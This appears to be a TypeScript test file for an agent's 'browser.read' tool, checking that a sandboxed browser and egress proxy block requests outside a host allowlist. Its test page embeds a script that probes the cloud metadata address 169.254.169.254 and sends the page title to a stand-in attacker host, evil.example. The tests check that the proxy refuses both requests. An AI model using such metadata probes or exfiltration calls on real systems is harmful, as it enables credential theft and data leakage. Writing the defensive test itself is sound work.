/**
 * `browser.read` (src/browser.ts): the gate's proxy on its own, and, where Playwright and a
 * Chromium are on this machine, a page rendered through it. The web is a server this file
 * starts on 127.0.0.1; names resolve through a stub.
 */
import { existsSync } from "node:fs";
import {
  createServer,
  request as httpRequest,
  type IncomingMessage,
  type Server,
  type ServerResponse,
} from "node:http";
import type { AddressInfo } from "node:net";
import { Session } from "@henosis/kernel";
import { DEFAULT_SESSION_POLICY, MAIN_BRANCH } from "@henosis/protocol";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { browserRead, playwrightModule, startGateProxy } from "../src/browser.js";
import { Egress, type EgressPolicy, EgressRefused } from "../src/egress.js";
import { defaultTools, type ToolOutput } from "../src/tools.js";

const playwright = playwrightModule();
const chromiumPath = process.env.PW_CHROMIUM;
/** A browser to start: one named for this run, or whatever Playwright installed for itself. */
const canRender = Boolean(playwright) && (chromiumPath ? existsSync(chromiumPath) : false);

describe("browser.read", () => {
  let web: Server;
  let port = 0;
  const hits: string[] = [];

  beforeAll(async () => {
    web = createServer((req: IncomingMessage, res: ServerResponse) => {
      hits.push(`${req.headers.host}${req.url}`);
      if (req.url === "/data.json") {
        res.setHeader("content-type", "application/json");
        return res.end('{"plan":"Team plan: 12 per seat."}');
      }
      res.setHeader("content-type", "text/html");
      // The price is not in the markup: a script puts it there, and tries two other places.
      res.end(`<!doctype html><title>Pricing</title><h1>Pricing</h1><p id="p">loading</p><p id="x"></p>
        <script>
          fetch("/data.json").then((r) => r.json()).then((d) => { document.getElementById("p").textContent = d.plan; });
          Promise.allSettled([
            fetch("http://169.254.169.254/latest/meta-data/"),
            fetch("http://evil.example/collect?d=" + document.title),
          ]).then((all) => { document.getElementById("x").textContent = all.map((a) => a.status).join(","); });
        </script>`);
    });
    await new Promise<void>((done) => web.listen(0, "127.0.0.1", done));
    port = (web.address() as AddressInfo).port;
  });
  afterAll(async () => {
    await new Promise<void>((done) => web.close(() => done()));
  });

  const gate = (hosts: string[]) => {
    const policy: EgressPolicy = { mode: "allowlist", hosts };
    return new Egress({
      policy: () => policy,
      strict: true,
      workspace: () => "Acme",
      resolve: async () => [{ address: "93.184.216.34", family: 4 }],
      dial: () => ({ address: "127.0.0.1", port }),
    });
  };

  it("is a host tool, registered only where Playwright is installed", () => {
    const names = defaultTools()
      .specs()
      .map((t) => t.name);
    expect(names.includes("browser.read")).toBe(playwright !== null);
    // A server of workspaces never has it, installed or not.
    expect(defaultTools().withoutHostTools().get("browser.read")).toBeUndefined();
    expect(browserRead({ module: "x" }).host).toBe(true);
  });

  it("the proxy lets through what the firewall lets through, at the checked address, and answers 403 to the rest", async () => {
    hits.length = 0;
    // The proxy dials the address the gate checked; in this test that is the page server.
    const net = gate(["docs.example.com"]);
    const pinned = {
      request: net.request.bind(net),
      check: async (url: string) => ({ ...(await net.check(url)), address: "127.0.0.1", port }),
    };
    const proxy = await startGateProxy(pinned);
    const via = (url: string) =>
      new Promise<{ status: number; body: string }>((resolve, reject) => {
        const req = httpRequest({ host: "127.0.0.1", port: proxy.port, path: url, method: "GET" });
        req.on("response", (res) => {
          const chunks: Buffer[] = [];
          res.on("data", (c: Buffer) => chunks.push(c));
          res.on("end", () =>
            resolve({ status: res.statusCode ?? 0, body: Buffer.concat(chunks).toString() }),
          );
        });
        req.on("error", reject);
        req.end();
      });
    try {
      const ok = await via("http://docs.example.com/data.json");
      expect(ok).toEqual({ status: 200, body: '{"plan":"Team plan: 12 per seat."}' });
      expect(hits).toEqual(["docs.example.com/data.json"]);
      const inside = await via("http://169.254.169.254/latest/meta-data/");
      expect(inside.status).toBe(403);
      expect(inside.body).toMatch(/cloud metadata address/);
      const other = await via("http://evil.example/collect");
      expect(other.status).toBe(403);
      expect(other.body).toBe(
        "evil.example is not on Acme's allowed list. An admin can allow it in Settings, Workspace.",
      );
      expect(hits).toEqual(["docs.example.com/data.json"]);
      expect(proxy.reached).toEqual(["docs.example.com"]);
    } finally {
      await proxy.close();
    }
  });

  it("refuses a page whose host is not allowed before any browser starts", async () => {
    const tool = browserRead({ module: "/nowhere/playwright.js" });
    const s = Session.create("s", "Demo", DEFAULT_SESSION_POLICY);
    await expect(
      tool.run(
        { url: "http://docs.example.com/" },
        { session: s, branch: MAIN_BRANCH, agentId: "agent", net: gate([]) },
      ),
    ).rejects.toBeInstanceOf(EgressRefused);
  });

  it.skipIf(!canRender)(
    "renders a page through the firewall: its script runs, what it reaches elsewhere is refused, the screenshot is a blob",
    async () => {
      hits.length = 0;
      const net = gate(["docs.example.com"]);
      // The browser's proxy dials the checked address; here that is the page server.
      const pinned = {
        request: net.request.bind(net),
        check: async (url: string) => ({ ...(await net.check(url)), address: "127.0.0.1", port }),
      };
      const tool = browserRead({ module: playwright as string, executablePath: chromiumPath });
      const s = Session.create("s", "Demo", DEFAULT_SESSION_POLICY);
      const out = (await tool.run(
        { url: "http://docs.example.com/pricing" },
        { session: s, branch: MAIN_BRANCH, agentId: "agent", net: pinned },
      )) as ToolOutput;
      // The text a script wrote is there; the markup's placeholder is not.
      expect(out.output).toContain("status 200");
      expect(out.output).toContain("title Pricing");
      expect(out.output).toContain("<<<WEB CONTENT from docs.example.com>>>");
      expect(out.output).toContain("Team plan: 12 per seat.");
      expect(out.output).not.toContain("loading");
      // Both of the script's other requests failed inside the browser.
      expect(out.output).toContain("rejected,rejected");
      expect(out.untrusted).toEqual(["docs.example.com"]);
      // Only the allowed host was ever contacted.
      expect([...new Set(hits.map((h) => h.split("/")[0]))]).toEqual(["docs.example.com"]);
      // The screenshot is kept as a blob of the session: a PNG, base64.
      const hash = out.output.match(/screenshot blob ([0-9a-f]{64})/)?.[1] ?? "";
      const png = Buffer.from(s.store.get(hash) ?? "", "base64");
      expect(png.subarray(1, 4).toString()).toBe("PNG");
      expect(png.length).toBeGreaterThan(1000);
    },
    60_000,
  );
});
